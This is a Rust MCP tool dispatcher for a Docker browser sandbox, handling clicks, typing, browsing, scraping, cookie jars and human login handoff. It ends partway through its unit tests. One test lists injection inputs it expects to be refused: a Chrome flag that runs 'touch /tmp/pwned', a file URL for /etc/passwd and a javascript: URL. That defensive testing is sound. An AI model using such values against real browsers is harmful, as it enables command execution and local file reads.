//! Shared MCP tool dispatcher used by both `serve` (SSE/HTTP) and `connect` (stdio).

#![allow(clippy::collapsible_if)]

use crate::docker::{
    AuthHandoffOptions, DockerClient, PageTextOptions, ProfileMount, Sandbox, novnc_url,
};
use crate::mcp::ToolResponse;

pub const TIER1_DENIED: &str = "FPSS Tier 1 (fpss-tier1) denies raw desktop tools and credential delivery; use the typed broker";

/// The host profile is authoritative. No guest argument can enroll a raw desktop
/// tool. Unknown or invalid profiles also fail closed.
pub fn raw_tools_allowed() -> bool {
    matches!(
        crate::fpss::ExecutionProfile::from_env(),
        Ok(crate::fpss::ExecutionProfile::Legacy)
    )
}

pub struct ToolContext<'a> {
    pub docker: &'a DockerClient,
    pub public_host: String,
    pub agent: Option<&'a crate::agent::AgentState>,
    pub profile_broker: Option<&'a crate::profile::ProfileBroker>,
    pub cookie_jars: Option<&'a crate::profile::CookieJarService>,
    pub owner: Option<String>,
}

pub fn resolve_owner(
    ctx: &ToolContext<'_>,
    args: &serde_json::Value,
    screen: u32,
) -> Option<String> {
    if let Some(owner) = &ctx.owner {
        if !owner.trim().is_empty() {
            return Some(owner.clone());
        }
    }
    if let Some(owner) = args.get("owner").and_then(|v| v.as_str()) {
        if !owner.trim().is_empty() {
            return Some(owner.to_string());
        }
    }
    if let Some(agent) = ctx.agent {
        if let Some(info) = agent.screen_info(screen) {
            if let Some(owner) = info.owner {
                if !owner.trim().is_empty() {
                    return Some(owner);
                }
            }
        }
    }
    None
}

pub fn profile_lock_error_value(err: &crate::profile::ProfileLockError) -> serde_json::Value {
    match err {
        crate::profile::ProfileLockError::Locked { profile, holder } => {
            serde_json::json!({
                "error": "profile_locked",
                "profile": profile,
                "holder": holder,
            })
        }
        crate::profile::ProfileLockError::Timeout {
            profile,
            timeout_ms,
            holder,
        } => serde_json::json!({
            "error": "profile_lock_timeout",
            "profile": profile,
            "timeout_ms": timeout_ms,
            "holder": holder,
        }),
        crate::profile::ProfileLockError::Io { profile, source } => {
            serde_json::json!({
                "error": "profile_lock_io_error",
                "profile": profile,
                "message": source.to_string(),
            })
        }
    }
}

pub fn acquire_tool_profile_lease(
    ctx: &ToolContext<'_>,
    tool: &str,
    args: &serde_json::Value,
    screen: u32,
) -> Result<Option<crate::profile::ProfileLease>, ToolResponse> {
    if tool != "browse" && tool != "page_text" {
        return Ok(None);
    }

    if let Some(broker) = ctx.profile_broker {
        let (profile_name, _) = resolve_profile_name(args, screen);
        let timeout_ms = args.get("timeout_ms").and_then(|v| v.as_u64()).unwrap_or(0);
        let owner = resolve_owner(ctx, args, screen);
        let holder =
            crate::profile::LockHolderInfo::new(Some(screen), Some(tool.to_string()), owner);
        match broker.acquire_with_holder(&profile_name, timeout_ms, Some(holder)) {
            Ok(lease) => Ok(Some(lease)),
            Err(e) => {
                let err_val = profile_lock_error_value(&e);
                Err(ToolResponse::error(
                    serde_json::to_string(&err_val).unwrap_or_else(|_| e.to_string()),
                ))
            }
        }
    } else {
        Ok(None)
    }
}

/// Resolve the noVNC URL for a sandbox using the configured public host.
pub fn novnc_url_for(ctx: &ToolContext<'_>, sandbox: &Sandbox) -> String {
    novnc_url_for_screen(ctx, sandbox, 0)
}

pub fn novnc_url_for_screen(ctx: &ToolContext<'_>, sandbox: &Sandbox, screen: u32) -> String {
    let port = sandbox.ports.novnc.unwrap_or(6080) + screen as u16;
    novnc_url(&ctx.public_host, port)
}

pub fn screen_for(args: &serde_json::Value) -> u32 {
    args.get("screen").and_then(|v| v.as_u64()).unwrap_or(0) as u32
}

pub fn display_for(screen: u32) -> String {
    format!(":{}", 99 + screen)
}

/// Validate the `screen` argument for tools.
pub fn requested_screen(args: &serde_json::Value) -> Result<u32, String> {
    Ok(screen_for(args))
}

pub fn parse_jars(args: &serde_json::Value) -> Vec<String> {
    if let Some(arr) = args.get("jars").and_then(|v| v.as_array()) {
        arr.iter()
            .filter_map(|v| v.as_str().map(|s| s.trim().to_string()))
            .filter(|s| !s.is_empty())
            .collect()
    } else if let Some(s) = args.get("jars").and_then(|v| v.as_str()) {
        s.split(',')
            .map(|p| p.trim().to_string())
            .filter(|p| !p.is_empty())
            .collect()
    } else {
        vec![]
    }
}

pub fn resolve_profile_name(args: &serde_json::Value, screen: u32) -> (String, bool) {
    let explicit_ephemeral = args
        .get("ephemeral")
        .and_then(|v| v.as_bool())
        .unwrap_or(false);
    let explicit_profile = args
        .get("use_profile")
        .or_else(|| args.get("profile"))
        .and_then(|v| v.as_str())
        .map(|s| s.to_string());

    if explicit_ephemeral {
        (format!("/tmp/ctx-{}", uuid::Uuid::new_v4()), true)
    } else if let Some(p) = explicit_profile {
        if let Some(suffix) = p.strip_prefix("/tmp/ctx-") {
            if uuid::Uuid::parse_str(suffix).is_ok() {
                return (p, true);
            }
        }
        (crate::profile::normalize_profile_name(&p), false)
    } else if args.get("jars").is_some() {
        // Jars declared without explicit profile name: launch ephemeral browser context
        (format!("/tmp/ctx-{}", uuid::Uuid::new_v4()), true)
    } else {
        (format!("screen-{screen}"), false)
    }
}

pub fn browse_command(url: &str, profile_dir: &str) -> String {
    browse_command_full(url, profile_dir, None, None)
}

pub fn browse_command_with_hydration(
    url: &str,
    profile_dir: &str,
    hydrated_json: Option<&str>,
) -> String {
    browse_command_full(url, profile_dir, hydrated_json, None)
}

pub const BROWSE_HYDRATE_SCRIPT: &str = r#"
import json
import os
import time

p = os.environ.get("REACH_PROFILE_DIR", "")
sf = "/workspace/.reach/state.json"
hydrated_str = os.environ.get("REACH_HYDRATED_JSON", "")
hydrated = json.loads(hydrated_str) if hydrated_str else None

cookies = None
if hydrated and hydrated.get("cookies"):
    cookies = hydrated.get("cookies", [])
else:
    has_c = any(
        os.path.exists(os.path.join(p, sub))
        for sub in ["Default/Network/Cookies", "Default/Cookies", "Cookies"]
    )
    if not has_c and os.path.exists(sf):
        try:
            with open(sf) as f:
                state = json.load(f)
            cookies = state.get("cookies", [])
        except Exception:
            cookies = None

if cookies:
    try:
        from playwright.sync_api import sync_playwright

        now = time.time()
        for c in cookies:
            if c.get("expires", -1) <= 0:
                c["expires"] = int(now + 86400 * 30)
        with sync_playwright() as pw:
            ctx = pw.chromium.launch_persistent_context(
                p, headless=True, args=["--no-sandbox"]
            )
            ctx.add_cookies(cookies)
            ctx.close()
    except Exception:
        pass
"#;

/// Only web URLs, plus the literal `about:blank` that `browse` defaults to.
fn is_browsable_url(url: &str) -> bool {
    let lower = url.to_ascii_lowercase();
    url == "about:blank" || lower.starts_with("http://") || lower.starts_with("https://")
}

const BROWSE_URL_DENIED: &str = "browse URL must start with http:// or https://";

/// Builds the Chrome launch command. A URL that is not http(s) yields a command
/// that only fails, so no caller can launch Chrome with it.
pub fn browse_command_full(
    url: &str,
    profile_dir: &str,
    hydrated_json: Option<&str>,
    cdp_port: Option<u16>,
) -> String {
    if !is_browsable_url(url) {
        return format!("echo '{BROWSE_URL_DENIED}' >&2; exit 2");
    }
    let quoted_profile = crate::docker::shell_single_quote(profile_dir);
    let quoted_hydrated = crate::docker::shell_single_quote(hydrated_json.unwrap_or(""));
    let quoted_script = crate::docker::shell_single_quote(BROWSE_HYDRATE_SCRIPT);

    let cdp_flag = match cdp_port {
        Some(port) => format!("--remote-debugging-port={port} "),
        None => String::new(),
    };

    let quoted_url = crate::docker::shell_single_quote(&url.replace('\'', "%27"));

    format!(
        "mkdir -p {quoted_profile} && \
         REACH_PROFILE_DIR={quoted_profile} REACH_HYDRATED_JSON={quoted_hydrated} \
         python3 -c {quoted_script} 2>/dev/null || true; \
         reach-chrome --no-sandbox --disable-gpu --no-first-run {cdp_flag}\
         --user-data-dir={quoted_profile} -- {quoted_url} >/dev/null 2>&1 &"
    )
}

pub const SCRAPE_SCRIPT: &str = r#"
import json
import os

payload = json.loads(os.environ.get("REACH_SCRAPE_PAYLOAD", "{}"))
url = payload.get("url", "")
selector = payload.get("selector", "body")
stealth = payload.get("stealth", True)

from scrapling import Fetcher, StealthyFetcher
cls = StealthyFetcher if stealth else Fetcher
r = cls().get(url)
elems = r.css(selector)
print(json.dumps([{'content': e.text, 'tag': e.tag} for e in elems]))
"#;

pub fn build_scrape_command(screen: u32, payload_json: &str) -> String {
    let display = display_for(screen);
    format!(
        "DISPLAY={display} REACH_SCRAPE_PAYLOAD={} python3 -c {}",
        crate::docker::shell_single_quote(payload_json),
        crate::docker::shell_single_quote(SCRAPE_SCRIPT),
    )
}

/// Model-facing sanitized and token-compact representation of `page_text` output.
///
/// Strips sensitive browser `cookies` (P0 security) and drops the raw `refs`
/// dictionary (which can span thousands of tokens). Interactive element tags
/// like `[@e1: link "Title" ...]` remain inline in `axtree`, and their coordinates
/// are stored in `GLOBAL_REF_TABLE` for backend resolution on `click`/`type`.
#[derive(Debug, Clone, serde::Serialize, serde::Deserialize, PartialEq)]
pub struct PageTextModelResponse {
    pub status: String,
    #[serde(skip_serializing_if = "Option::is_none")]
    pub url: Option<String>,
    #[serde(skip_serializing_if = "Option::is_none")]
    pub title: Option<String>,
    #[serde(skip_serializing_if = "Option::is_none")]
    pub query: Option<String>,
    #[serde(skip_serializing_if = "Option::is_none")]
    pub matches_count: Option<usize>,
    #[serde(skip_serializing_if = "Option::is_none")]
    pub elements_count: Option<usize>,
    #[serde(skip_serializing_if = "Option::is_none")]
    pub axtree: Option<String>,
    #[serde(skip_serializing_if = "Option::is_none")]
    pub text: Option<String>,
    #[serde(skip_serializing_if = "Option::is_none")]
    pub help: Option<Vec<String>>,
    #[serde(skip_serializing_if = "Option::is_none")]
    pub truncated: Option<bool>,
    #[serde(skip_serializing_if = "Option::is_none")]
    pub message: Option<String>,
}

/// Format and sanitize raw `PageTextOutput` for model consumption according to AXI standards.
pub fn format_page_text_response(
    out: crate::docker::PageTextOutput,
    requested_format: &str,
    view_mode: &str,
    max_lines: usize,
    query: Option<&str>,
) -> PageTextModelResponse {
    let elements_count = out.refs.as_ref().map(|r| r.len());
    let is_full = view_mode.eq_ignore_ascii_case("full");
    let mut any_truncated = false;
    let query_clean = query.and_then(|q| {
        let trimmed = q.trim();
        if trimmed.is_empty() {
            None
        } else {
            Some(trimmed)
        }
    });

    let (axtree, query_matches_axtree) = match requested_format {
        "text" => (None, None),
        _ => {
            if let Some(tree) = out.axtree {
                let lines: Vec<&str> = tree.lines().collect();
                let (filtered_lines, match_count) = if let Some(q) = query_clean {
                    let terms: Vec<String> = q
                        .split_whitespace()
                        .map(|t| t.to_lowercase())
                        .collect();
                    let matches: Vec<&str> = lines
                        .iter()
                        .copied()
                        .filter(|line| {
                            let lower = line.to_lowercase();
                            terms.iter().any(|t| lower.contains(t))
                        })
                        .collect();
                    let count = matches.len();
                    (matches, Some(count))
                } else {
                    (lines, None)
                };

                if !is_full && filtered_lines.len() > max_lines {
                    let preview = filtered_lines[..max_lines].join("\n");
                    any_truncated = true;
                    (
                        Some(format!(
                            "{}\n... [truncated {} lines ({} total). Pass view=\"full\" or a CSS `selector` to narrow]",
                            preview,
                            filtered_lines.len() - max_lines,
                            filtered_lines.len()
                        )),
                        match_count,
                    )
                } else if filtered_lines.is_empty() && query_clean.is_some() {
                    (
                        Some(format!(
                            "... [0 matching elements found for query \"{}\"]",
                            query_clean.unwrap()
                        )),
                        match_count,
                    )
                } else {
                    (Some(filtered_lines.join("\n")), match_count)
                }
            } else {
                (None, None)
            }
        }
    };

    let text = match requested_format {
        "axtree" => None,
        _ => {
            if let Some(txt) = out.text {
                let lines: Vec<&str> = txt.lines().collect();
                let filtered_lines: Vec<&str> = if let Some(q) = query_clean {
                    let terms: Vec<String> = q
                        .split_whitespace()
                        .map(|t| t.to_lowercase())
                        .collect();
                    lines
                        .into_iter()
                        .filter(|line| {
                            let lower = line.to_lowercase();
                            terms.iter().any(|t| lower.contains(t))
                        })
                        .collect()
                } else {
                    lines
                };

                if !is_full && filtered_lines.len() > max_lines {
                    let preview = filtered_lines[..max_lines].join("\n");
                    any_truncated = true;
                    Some(format!(
                        "{}\n... [truncated {} lines ({} total). Pass view=\"full\" or a CSS `selector` to narrow]",
                        preview,
                        filtered_lines.len() - max_lines,
                        filtered_lines.len()
                    ))
                } else {
                    Some(filtered_lines.join("\n"))
                }
            } else {
                None
            }
        }
    };

    // Extract deterministic help hints based on visible element refs
    let mut help_hints = Vec::new();
    if let Some(ref tree_content) = axtree {
        let mut refs_found = Vec::new();
        for word in tree_content.split_whitespace() {
            if let Some(pos) = word.find("@e") {
                let clean: String = word[pos..]
                    .chars()
                    .take_while(|c| c.is_ascii_alphanumeric() || *c == '@')
                    .collect();
                if clean.len() >= 3 && !refs_found.contains(&clean) {
                    refs_found.push(clean);
                    if refs_found.len() >= 2 {
                        break;
                    }
                }
            }
        }
        if !refs_found.is_empty() {
            help_hints.push(format!("Run click(ref=\"{}\")", refs_found[0]));
            if refs_found.len() > 1 {
                help_hints.push(format!(
                    "Run type(ref=\"{}\", text=\"...\", submit=true)",
                    refs_found[1]
                ));
            }
        }
    }

    PageTextModelResponse {
        status: out.status,
        url: out.url,
        title: out.title,
        query: query_clean.map(|s| s.to_string()),
        matches_count: query_matches_axtree,
        elements_count,
        axtree,
        text,
        help: if !help_hints.is_empty() {
            Some(help_hints)
        } else {
            None
        },
        truncated: if any_truncated { Some(true) } else { None },
        message: out.message,
    }
}

/// Returns whether a tool performs active work on a screen.
pub fn is_active_tool(tool: &str) -> bool {
    matches!(
        tool,
        "click"
            | "type"
            | "key"
            | "browse"
            | "scrape"
            | "page_text"
            | "auth_handoff"
            | "playwright_eval"
            | "exec"
    )
}

pub async fn dispatch(
    ctx: &ToolContext<'_>,
    tool: &str,
    args: &serde_json::Value,
    target: &str,
) -> ToolResponse {
    if !raw_tools_allowed() {
        return ToolResponse::error(TIER1_DENIED);
    }
    let screen = screen_for(args);
    let display = display_for(screen);

    if let Some(agent) = ctx.agent {
        if let Some(info) = agent.screen_info(screen) {
            if info.phase != crate::agent::ScreenPhase::AgentActive
                && info.phase != crate::agent::ScreenPhase::Idle
            {
                return ToolResponse::error(format!(
                    "takeover is active on screen {screen} (phase: {:?}, handoff_gen: {})",
                    info.phase, info.handoff_gen
                ));
            }
        }
    }

    let _profile_lease = match acquire_tool_profile_lease(ctx, tool, args, screen) {
        Ok(l) => l,
        Err(err_resp) => return err_resp,
    };

    let _busy_guard = if is_active_tool(tool) {
        ctx.agent.map(|a| a.mark_busy(screen))
    } else {
        None
    };

    let resp = match tool {
        "screenshot" => match ctx.docker.screenshot(target, &display).await {
            Ok(bytes) => {
                use base64::Engine;
                ToolResponse::image(
                    base64::engine::general_purpose::STANDARD.encode(&bytes),
                    "image/png",
                )
            }
            Err(e) => ToolResponse::error(e.to_string()),
        },
        "click" => {
            let btn = match args.get("button").and_then(|v| v.as_str()) {
                Some("right") => "3",
                Some("middle") => "2",
                _ => "1",
            };
            let reference = args.get("ref").and_then(|v| v.as_str());
            let (x, y) = if let Some(ref_str) = reference {
                match crate::refs::resolve_ref(target, screen, ref_str) {
                    Some(el) => match el.target_coordinates() {
                        Some(coords) => coords,
                        None => {
                            return ToolResponse::error(format!(
                                "ref '{ref_str}' has no valid coordinates"
                            ));
                        }
                    },
                    None => {
                        return ToolResponse::error(format!(
                            "ref '{ref_str}' not found on screen {screen}. Call page_text first to refresh refs."
                        ));
                    }
                }
            } else {
                let x = args.get("x").and_then(|v| v.as_i64()).unwrap_or(0);
                let y = args.get("y").and_then(|v| v.as_i64()).unwrap_or(0);
                (x, y)
            };
            sh(
                ctx,
                target,
                screen,
                &format!("xdotool mousemove {x} {y} click {btn}"),
            )
            .await
        }
        "type" => {
            let text = args.get("text").and_then(|v| v.as_str()).unwrap_or("");
            let reference = args.get("ref").and_then(|v| v.as_str());
            let clear = args.get("clear").and_then(|v| v.as_bool()).unwrap_or(false);
            let submit = args.get("submit").and_then(|v| v.as_bool()).unwrap_or(false);

            if let Some(ref_str) = reference {
                match crate::refs::resolve_ref(target, screen, ref_str) {
                    Some(el) => {
                        let (cx, cy) = match el.target_coordinates() {
                            Some(coords) => coords,
                            None => {
                                return ToolResponse::error(format!(
                                    "ref '{ref_str}' has no valid coordinates"
                                ));
                            }
                        };
                        let mut script = format!("xdotool mousemove {cx} {cy} click 1");
                        if clear {
                            script.push_str(" && xdotool key ctrl+a BackSpace");
                        }
                        script.push_str(&format!(
                            " && xdotool type -- '{}'",
                            text.replace('\'', "'\\''")
                        ));
                        if submit {
                            script.push_str(" && xdotool key Return");
                        }
                        sh(ctx, target, screen, &script).await
                    }
                    None => ToolResponse::error(format!(
                        "ref '{ref_str}' not found on screen {screen}. Call page_text first to refresh refs."
                    )),
                }
            } else {
                let mut script = String::new();
                if clear {
                    script.push_str("xdotool key ctrl+a BackSpace && ");
                }
                script.push_str(&format!(
                    "xdotool type -- '{}'",
                    text.replace('\'', "'\\''")
                ));
                if submit {
                    script.push_str(" && xdotool key Return");
                }
                sh(ctx, target, screen, &script).await
            }
        }
        "key" => {
            let combo = args
                .get("combo")
                .and_then(|v| v.as_str())
                .unwrap_or("Return");
            if combo.is_empty()
                || !combo.chars().all(|c| {
                    c.is_ascii_alphanumeric() || matches!(c, '+' | '_' | '-' | '[' | ']' | ':')
                })
            {
                return ToolResponse::error(format!(
                    "invalid or unsafe key combo: '{combo}'. Must only contain alphanumeric characters, '+', '_', '-', ':', and brackets"
                ));
            }
            sh(ctx, target, screen, &format!("xdotool key {combo}")).await
        }
        "browse" => {
            let url = args
                .get("url")
                .and_then(|v| v.as_str())
                .unwrap_or("about:blank");
            if !is_browsable_url(url) {
                return ToolResponse::error(BROWSE_URL_DENIED);
            }
            let snapshot = args
                .get("snapshot")
                .and_then(|v| v.as_bool())
                .unwrap_or(false);
            let (profile_name, is_ephemeral) = resolve_profile_name(args, screen);
            let profile_dir = if is_ephemeral {
                profile_name.clone()
            } else {
                ProfileMount::container_path_for(&profile_name)
            };

            let declared_jars = parse_jars(args);
            let hydrated_json = if !declared_jars.is_empty() {
                if let Some(jars_svc) = ctx.cookie_jars {
                    let st = jars_svc.hydrate_jars(&declared_jars);
                    serde_json::to_string(&st).ok()
                } else {
                    None
                }
            } else {
                None
            };

            let cdp_port = 9222 + screen as u16;
            let launch_cmd =
                browse_command_full(url, &profile_dir, hydrated_json.as_deref(), Some(cdp_port));
            let sh_resp = sh(ctx, target, screen, &launch_cmd).await;
            if sh_resp.is_error || !snapshot {
                return sh_resp;
            }

            // Inline snapshot requested: wait briefly and extract compact AXTree
            let query = args.get("query").and_then(|v| v.as_str());
            let requested_format = args
                .get("format")
                .and_then(|v| v.as_str())
                .unwrap_or("axtree");
            let view_mode = args
                .get("view")
                .and_then(|v| v.as_str())
                .unwrap_or("compact");
            let max_lines = args
                .get("max_lines")
                .and_then(|v| v.as_u64())
                .map(|n| n as usize)
                .unwrap_or(200);
            let opts = PageTextOptions {
                url: url.to_string(),
                wait_for: args
                    .get("wait_for")
                    .and_then(|v| v.as_str())
                    .map(str::to_string),
                selector: args
                    .get("selector")
                    .and_then(|v| v.as_str())
                    .map(str::to_string),
                format: Some(requested_format.to_string()),
                timeout_ms: args
                    .get("timeout_ms")
                    .and_then(|v| v.as_u64())
                    .unwrap_or(15_000),
                user_data_dir: Some(profile_dir),
                display: Some(display.clone()),
                hydrated_cookies: None,
            };
            match ctx.docker.page_text(target, &opts).await {
                Ok(out) => {
                    if let Some(map) = &out.refs {
                        crate::refs::global_ref_table().set_refs(target, screen, map.clone());
                        crate::refs::save_refs_to_disk(target, screen, map);
                    }
                    let resp = format_page_text_response(
                        out,
                        requested_format,
                        view_mode,
                        max_lines,
                        query,
                    );
                    match serde_json::to_string_pretty(&resp) {
                        Ok(s) => ToolResponse::text(s),
                        Err(_) => sh_resp,
                    }
                }
                Err(_) => sh_resp,
            }
        }
        "scrape" => {
            let url = args.get("url").and_then(|v| v.as_str()).unwrap_or("");
            let sel = args
                .get("selector")
                .and_then(|v| v.as_str())
                .unwrap_or("body");
            let stealth = args
                .get("stealth")
                .and_then(|v| v.as_bool())
                .unwrap_or(true);
            let payload = serde_json::json!({
                "url": url,
                "selector": sel,
                "stealth": stealth,
            });
            let payload_str = match serde_json::to_string(&payload) {
                Ok(s) => s,
                Err(e) => return ToolResponse::error(e.to_string()),
            };
            let cmd = build_scrape_command(screen, &payload_str);
            match ctx
                .docker
                .exec(target, &["bash".into(), "-c".into(), cmd])
                .await
            {
                Ok(out) if out.exit_code == 0 => ToolResponse::text(out.stdout),
                Ok(out) => ToolResponse::error(format!("exit {}: {}", out.exit_code, out.stderr)),
                Err(e) => ToolResponse::error(e.to_string()),
            }
        }
        "playwright_eval" => {
            let script = args.get("script").and_then(|v| v.as_str()).unwrap_or("");
            if let Err(resp) = require_allow_exec(ctx, target, "playwright_eval").await {
                return resp;
            }
            py(ctx, target, screen, script).await
        }
        "exec" => {
            let cmd = args
                .get("command")
                .and_then(|v| v.as_str())
                .unwrap_or("echo");
            if let Err(resp) = require_allow_exec(ctx, target, "exec").await {
                return resp;
            }
            sh(ctx, target, screen, cmd).await
        }
        "page_text" => {
            let url = match args.get("url").and_then(|v| v.as_str()) {
                Some(u) if !u.is_empty() => u.to_string(),
                _ => return ToolResponse::error("page_text: missing required `url`"),
            };
            let (profile_name, is_ephemeral) = resolve_profile_name(args, screen);
            let user_data_dir = if is_ephemeral {
                profile_name.clone()
            } else {
                ProfileMount::container_path_for(&profile_name)
            };

            let declared_jars = parse_jars(args);
            let hydrated_cookies = if !declared_jars.is_empty() {
                ctx.cookie_jars
                    .map(|svc| svc.hydrate_jars(&declared_jars).cookies)
            } else {
                None
            };

            let requested_format = args
                .get("format")
                .and_then(|v| v.as_str())
                .unwrap_or("both");

            let view_mode = args
                .get("view")
                .and_then(|v| v.as_str())
                .unwrap_or("compact");

            let max_lines = args
                .get("max_lines")
                .and_then(|v| v.as_u64())
                .map(|n| n as usize)
                .unwrap_or(200);

            let query = args.get("query").and_then(|v| v.as_str());

            let opts = PageTextOptions {
                url,
                wait_for: args
                    .get("wait_for")
                    .and_then(|v| v.as_str())
                    .map(str::to_string),
                selector: args
                    .get("selector")
                    .and_then(|v| v.as_str())
                    .map(str::to_string),
                format: Some(requested_format.to_string()),
                timeout_ms: args
                    .get("timeout_ms")
                    .and_then(|v| v.as_u64())
                    .unwrap_or(30_000),
                user_data_dir: Some(user_data_dir),
                display: Some(display.clone()),
                hydrated_cookies,
            };
            match ctx.docker.page_text(target, &opts).await {
                Ok(out) => {
                    if let Some(map) = &out.refs {
                        crate::refs::global_ref_table().set_refs(target, screen, map.clone());
                        crate::refs::save_refs_to_disk(target, screen, map);
                    }
                    if !declared_jars.is_empty() && !out.cookies.is_empty() {
                        if let Some(jars_svc) = ctx.cookie_jars {
                            let _ = jars_svc.dump_cookies_to_jars(&out.cookies, &declared_jars);
                        }
                    }
                    let resp = format_page_text_response(
                        out,
                        requested_format,
                        view_mode,
                        max_lines,
                        query,
                    );
                    match serde_json::to_string_pretty(&resp) {
                        Ok(s) => ToolResponse::text(s),
                        Err(e) => ToolResponse::error(e.to_string()),
                    }
                }
                Err(e) => ToolResponse::error(e.to_string()),
            }
        }
        "auth_handoff" => {
            let url = match args.get("url").and_then(|v| v.as_str()) {
                Some(u) if !u.is_empty() => u.to_string(),
                _ => return ToolResponse::error("auth_handoff: missing required `url`"),
            };

            let (profile_name, _) = resolve_profile_name(args, screen);

            let opts = AuthHandoffOptions {
                url: url.clone(),
                wait_for_selector: args
                    .get("wait_for_selector")
                    .and_then(|v| v.as_str())
                    .map(str::to_string),
                wait_for_url_contains: args
                    .get("wait_for_url_contains")
                    .and_then(|v| v.as_str())
                    .map(str::to_string),
                timeout_seconds: args
                    .get("timeout_seconds")
                    .and_then(|v| v.as_u64())
                    .unwrap_or(300),
                user_data_dir: Some(ProfileMount::container_path_for(&profile_name)),
                display: Some(display.clone()),
                storage_state: args.get("storage_state").and_then(|v| {
                    if let Some(s) = v.as_str() {
                        Some(s.to_string())
                    } else if v.is_object() {
                        serde_json::to_string(v).ok()
                    } else {
                        None
                    }
                }),
                reason: args
                    .get("reason")
                    .and_then(|v| v.as_str())
                    .map(str::to_string),
            };

            // Resolve the noVNC URL up-front so we can include it in the
            // response no matter which branch the helper takes.
            let vnc = match ctx.docker.find(target).await {
                Ok(sandbox) => novnc_url_for_screen(ctx, &sandbox, screen),
                Err(_) => novnc_url(&ctx.public_host, 6080 + screen as u16),
            };

            match ctx.docker.auth_handoff(target, &opts).await {
                Ok(out) => {
                    if let Some(agent) = ctx.agent {
                        if out.status == "auth_required" {
                            let reason = opts
                                .reason
                                .clone()
                                .or_else(|| Some("takeover requested".to_string()));
                            let _ = agent.request_takeover(screen, reason, Some(vnc.clone()));
                        } else if out.status == "authenticated" {
                            let _ = agent.set_takeover(screen, false, None);
                        }
                    }
                    let body = serde_json::json!({
                        "status": out.status,
                        "vnc_url": vnc,
                        "url": out.url,
                        "message": out.message,
                        "instructions": "Open the vnc_url in your browser to log in. Re-call \
                                          `auth_handoff` (with wait_for_*) or `page_text` once done.",
                    });
                    match serde_json::to_string_pretty(&body) {
                        Ok(s) => ToolResponse::text(s),
                        Err(e) => ToolResponse::error(e.to_string()),
                    }
                }
                Err(e) => {
                    let body = serde_json::json!({
                        "status": "error",
                        "vnc_url": vnc,
                        "message": e.to_string(),
                    });
                    ToolResponse::error(
                        serde_json::to_string_pretty(&body).unwrap_or_else(|_| e.to_string()),
                    )
                }
            }
        }
        "live_view" => match ctx.docker.find(target).await {
            Ok(sb) => {
                let busy = if let Some(agent) = ctx.agent {
                    agent.is_busy(screen)
                } else {
                    ctx.docker
                        .exec(
                            target,
                            &[
                                "bash".into(),
                                "-c".into(),
                                format!("DISPLAY={display} xdotool getactivewindow"),
                            ],
                        )
                        .await
                        .map(|o| o.exit_code == 0)
                        .unwrap_or(false)
                };
                ToolResponse::text(
                    serde_json::json!({
                        "novnc_url": novnc_url_for_screen(ctx, &sb, screen),
                        "screen": screen,
                        "display": display,
                        "busy": busy,
                    })
                    .to_string(),
                )
            }
            Err(e) => ToolResponse::error(e.to_string()),
        },
        _ => ToolResponse::error(format!("unknown tool: {tool}")),
    };

    if let Some(agent) = ctx.agent {
        if let Some(info) = agent.screen_info(screen) {
            if info.phase == crate::agent::ScreenPhase::HumanActive {
                return ToolResponse::error(format!(
                    "executed_during_takeover: screen {screen} transitioned to HumanActive (handoff_gen: {})",
                    info.handoff_gen
                ));
            }
        }
    }

    resp
}

async fn require_allow_exec(
    ctx: &ToolContext<'_>,
    target: &str,
    tool_name: &str,
) -> Result<(), ToolResponse> {
    match ctx.docker.find(target).await {
        Ok(sandbox) => {
            if !sandbox.allow_exec {
                return Err(ToolResponse::error(format!(
                    "{tool_name} capability denied: sandbox '{target}' was created without --allow-exec"
                )));
            }
            Ok(())
        }
        Err(e) => Err(ToolResponse::error(format!(
            "{tool_name}: failed to inspect sandbox '{target}': {e}"
        ))),
    }
}

async fn sh(ctx: &ToolContext<'_>, target: &str, screen: u32, cmd: &str) -> ToolResponse {
    let display = display_for(screen);
    match ctx
        .docker
        .exec(
            target,
            &[
                "bash".into(),
                "-c".into(),
                format!("DISPLAY={display} {cmd}"),
            ],
        )
        .await
    {
        Ok(out) if out.exit_code == 0 => ToolResponse::text(if out.stdout.is_empty() {
            "ok".into()
        } else {
            out.stdout
        }),
        Ok(out) => ToolResponse::error(format!("exit {}: {}", out.exit_code, out.stderr)),
        Err(e) => ToolResponse::error(e.to_string()),
    }
}

async fn py(ctx: &ToolContext<'_>, target: &str, screen: u32, script: &str) -> ToolResponse {
    let display = display_for(screen);
    match ctx
        .docker
        .exec(
            target,
            &[
                "bash".into(),
                "-c".into(),
                format!("DISPLAY={display} python3 -c \"$1\""),
                "--".into(),
                script.into(),
            ],
        )
        .await
    {
        Ok(out) if out.exit_code == 0 => ToolResponse::text(out.stdout),
        Ok(out) => ToolResponse::error(format!("exit {}: {}", out.exit_code, out.stderr)),
        Err(e) => ToolResponse::error(e.to_string()),
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn screen_for_and_display_for() {
        assert_eq!(screen_for(&serde_json::json!({})), 0);
        assert_eq!(screen_for(&serde_json::json!({"screen": 0})), 0);
        assert_eq!(screen_for(&serde_json::json!({"screen": 1})), 1);
        assert_eq!(screen_for(&serde_json::json!({"screen": 5})), 5);
        assert_eq!(display_for(0), ":99");
        assert_eq!(display_for(1), ":100");
    }

    #[test]
    fn requested_screen_accepts_all_screens() {
        assert_eq!(requested_screen(&serde_json::json!({})), Ok(0));
        assert_eq!(requested_screen(&serde_json::json!({"screen": 0})), Ok(0));
        assert_eq!(requested_screen(&serde_json::json!({"screen": 1})), Ok(1));
    }

    #[test]
    fn browse_command_uses_wrapper_and_profile() {
        let cmd = browse_command(
            "https://ex.com/a?b='c'",
            "/home/sandbox/.config/google-chrome-profiles/default",
        );
        assert!(cmd.starts_with("mkdir -p"));
        assert!(cmd.contains("reach-chrome "));
        assert!(
            cmd.contains("--user-data-dir='/home/sandbox/.config/google-chrome-profiles/default'")
        );
        assert!(cmd.contains("%27c%27"));
        assert!(cmd.ends_with(" &"));
    }

    #[test]
    fn browse_command_refuses_flag_like_and_non_web_urls() {
        for url in [
            "--renderer-cmd-prefix=touch /tmp/pwned",
            "-incognito",
            " https://example.com",
            "file:///etc/passwd",
            "javascript:alert(1)",
            "",
        ] {
            let cmd = browse_command_full(url, "/tmp/p", None, Some(9222));
            assert!(!cmd.contains("reach-chrome"), "launched Chrome for {url:?}");
            assert!(cmd.ends_with("exit 2"));
        }
        for url in ["http://example.com", "HTTPS://example.com", "about:blank"] {
            let cmd = browse_command_full(url, "/tmp/p", None, Some(9222));
            assert!(cmd.contains(&format!(" -- '{url}' ")), "{cmd}");
        }
    }

    #[test]
    fn active_tool_identification() {
